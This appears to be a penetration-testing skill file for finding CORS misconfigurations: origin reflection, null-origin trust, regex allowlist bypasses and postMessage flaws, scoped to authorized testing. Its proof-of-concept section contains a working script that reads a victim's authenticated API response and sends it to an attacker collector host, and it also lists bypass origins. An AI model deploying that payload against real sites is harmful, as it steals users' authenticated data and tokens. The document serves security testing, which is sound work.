---
name: hunt-cors
description: "Hunt CORS misconfiguration — reflect-any-origin with credentials, null-origin trust, weak origin-regex bypasses (suffix/prefix/substring match, unescaped dot, attacker-controlled subdomain), scheme downgrade (http origin trusted), and postMessage origin-check flaws. The impact is cross-origin theft of authenticated data (CSRF-token, PII, API responses) when `Access-Control-Allow-Credentials: true` meets a reflected/weak origin. Owned by this skill per the hunt-api-misconfig hand-off. Distinct from [[hunt-csrf]] (state change) — CORS reads cross-origin. Use when a response carries `Access-Control-Allow-Origin`, when an endpoint returns sensitive JSON to an authenticated session, or when a page uses postMessage. High when authenticated data is exfiltrated cross-origin; the fetch PoC from an attacker origin is the proof."
sources: curated_methodology
report_count: 0
---

# HUNT-CORS — CORS & Cross-Origin Trust Misconfiguration

CORS bugs let a page on **attacker.com** read a response the browser only sends
because the victim is logged in. The dangerous combination is a **trusted,
attacker-influenced origin** plus **`Access-Control-Allow-Credentials: true`** on
an endpoint that returns sensitive data. Authorized testing only.

## The Proof Bar (read first)
A CORS finding is proven by a **working cross-origin read**: a fetch from an
origin you control, with `credentials: 'include'`, that returns the victim's
authenticated data to your page. Show:
1. The response headers reflecting/allowing your origin **with**
   `Allow-Credentials: true`.
2. A runnable PoC (hosted on an origin you own) that reads a victim-only value.

`Allow-Origin: *` **without** credentials, or reflected origin **without**
`Allow-Credentials: true`, is usually **not** exploitable for authenticated data
(the browser strips cookies) — say so honestly and downgrade. Don't report a
wildcard on a public, unauthenticated endpoint as if it leaked user data.

---

## Attack Surface Signals
```
Any response with  Access-Control-Allow-Origin: <reflected>  + Allow-Credentials: true
/api/* returning JSON to an authenticated session (tokens, profile, balance)
Origin: null trusted (sandboxed iframe, data:, redirect chains)
postMessage listeners (window.addEventListener('message', ...))
```
Probe by sending an `Origin:` header and reading what comes back.

---

## Misconfiguration Classes

### 1. Reflect-any-origin + credentials (the classic)
Request `Origin: https://attacker.com` → response echoes it in
`Access-Control-Allow-Origin` and sets `Allow-Credentials: true`. Any site reads
the authenticated response. **High/Critical** depending on the data.

### 2. Null-origin trust
`Access-Control-Allow-Origin: null` is trusted. `null` is reachable from a
sandboxed iframe (`<iframe sandbox="allow-scripts" srcdoc=...>`), `data:` URLs,
and some redirect chains — so it is attacker-reachable, not safe.

### 3. Weak origin-regex / allowlist bypass
The server allowlists `example.com` but matches loosely. Test each:
- **Suffix match**: `attackerexample.com` (no separator) is accepted.
- **Prefix match**: `example.com.attacker.com` is accepted.
- **Substring**: `attacker.com?example.com` or `example.com.evil.com`.
- **Unescaped dot** in regex: `exampleXcom` → register `examplexcom`.
- **Subdomain wildcard**: any `*.example.com` trusted → chain an XSS or a
  dangling/takeover subdomain ([[hunt-source-leak]] / subdomain takeover).
- **Scheme downgrade**: `http://example.com` trusted → a network (MITM) position reads it.
- **Port confusion**: `example.com:evil` or non-standard port accepted.

### 4. postMessage origin flaws
A `message` listener that doesn't check `event.origin` (or checks with
`indexOf`/`startsWith`) accepts messages from any/attacker frame → DOM-XSS or
token theft. Conversely, a sender posting to `targetOrigin: '*'` leaks data to a
framing attacker.

---

## PoC Pattern (host on an origin you own)
```html
<script>
fetch('https://victim.example.com/api/me', {credentials:'include'})
  .then(r => r.text())
  .then(d => fetch('https://collector.attacker.com/x?d=' + encodeURIComponent(d)));
</script>
```
Run it while authenticated to the victim as a **test account you own**; confirm
the collector receives the account's private data. For `null`-origin, deliver the
same script from a sandboxed iframe.

## Methodology
1. Enumerate endpoints returning sensitive JSON to an authenticated session.
2. For each, replay with a crafted `Origin:` and inspect the two response
   headers (`Allow-Origin`, `Allow-Credentials`).
3. Walk the bypass list in §3 until one origin you can register/control is
   trusted *with* credentials.
4. Build the fetch PoC, prove the cross-origin read of a victim-only value.
5. For postMessage, read the listener source and show an attacker frame's
   message reaching a sink.

## Severity
- **High/Critical**: authenticated, sensitive data read cross-origin (tokens,
  PII, CSRF tokens that unlock [[hunt-csrf]] or [[hunt-ato]]).
- **Medium**: trusted attacker-origin with credentials but only low-sensitivity
  data reachable.
- **Info/downgrade**: wildcard without credentials on public data, or reflected
  origin without `Allow-Credentials: true`.

Bind the request (crafted `Origin`) and response (reflecting headers) plus the
PoC result. Hand off: stolen CSRF token → [[hunt-csrf]]; stolen session/reset
material → [[hunt-ato]].
